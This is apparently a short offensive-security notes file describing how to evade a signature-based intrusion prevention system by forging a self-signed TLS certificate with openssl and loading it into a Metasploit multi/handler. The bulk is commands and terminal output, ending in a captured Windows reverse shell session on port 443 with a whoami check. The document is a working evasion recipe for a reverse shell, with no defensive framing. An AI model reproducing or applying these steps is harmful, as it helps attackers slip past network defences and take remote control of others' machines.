# Signature-IPS-bypass 101
forging cert to bypass Signature based IPS 

**IPS bypass**

Forge Cert
```
┌──(kali㉿kali)-[~]
└─$ openssl req -new -x509 -nodes -out cert.crt -keyout priv.key

...+++++++++++++++++++++++++++++++++++++++*..+...+............+++++++++++++++++++++++++++++++++++++++*....+...+...+..+.......+..+.+...............+.....+...+.........+.......+...+......+..+............+..........+..+....+.........+.....+...+...+.........+.+............+...+.....+......+...+..........+..+.............+..+...+..................+...+.+......+..+.............+.........+.........+.........+...+..+......+......+....+..+.........+......++++++
....+.....+.+..+.+.....+......+.+...+++++++++++++++++++++++++++++++++++++++*...+..+...+..........+...............+..+.+..+++++++++++++++++++++++++++++++++++++++*.......+.+...........+....+....................+....+...+.....+.........+..................+.......+.....+...+.+.....+.++++++
-----
You are about to be asked to enter information that will be incorporated
into your certificate request.
What you are about to enter is what is called a Distinguished Name or a DN.
There are quite a few fields but you can leave some blank
For some fields there will be a default value,
If you enter '.', the field will be left blank.
-----
Country Name (2 letter code) [AU]:US
State or Province Name (full name) [Some-State]:GA
Locality Name (eg, city) []:Atlanta
Organization Name (eg, company) [Internet Widgits Pty Ltd]:Viet
Organizational Unit Name (eg, section) []:VT
Common Name (e.g. server FQDN or YOUR name) []:viet.com
Email Address []:viet@gmail.com
                                                                             

```
Change setting 
CipherString=DEFAULT
```
sudo vim /etc/ssl/openssl.cnf
```

Convert to pem 
```
cat priv.key cert.crt > forge.pem
```

Select HandlerSSLCert 
```
msf6 exploit(multi/handler) > set HandlerSSLCert /home/kali/forge.pem
HandlerSSLCert => /home/kali/forge.pem
msf6 exploit(multi/handler) > show options

Payload options (windows/x64/shell_reverse_tcp):

   Name      Current Setting  Required  Description
   ----      ---------------  --------  -----------
   EXITFUNC  process          yes       Exit technique (Accepted: '', seh, thread, process, none)
   LHOST     10.10.14.72      yes       The listen address (an interface may be specified)
   LPORT     4444             yes       The listen port



Exploit target:

   Id  Name
   --  ----
   0   Wildcard Target



View the full module info with the info, or info -d command.

msf6 exploit(multi/handler) > set lport 443
lport => 443
msf6 exploit(multi/handler) > exploit
[*] Started reverse TCP handler on 10.10.14.72:443 
[*] Command shell session 1 opened (10.10.14.72:443 -> 10.10.10.146:44370) at 2025-08-12 13:31:51 -0400


Shell Banner:
Microsoft Windows [Version 10.0.22621.5624]
-----
          

C:\Users\User\Downloads>whoami
whoami
windev2407eval\user

C:\Users\User\Downloads>exit
exit

```
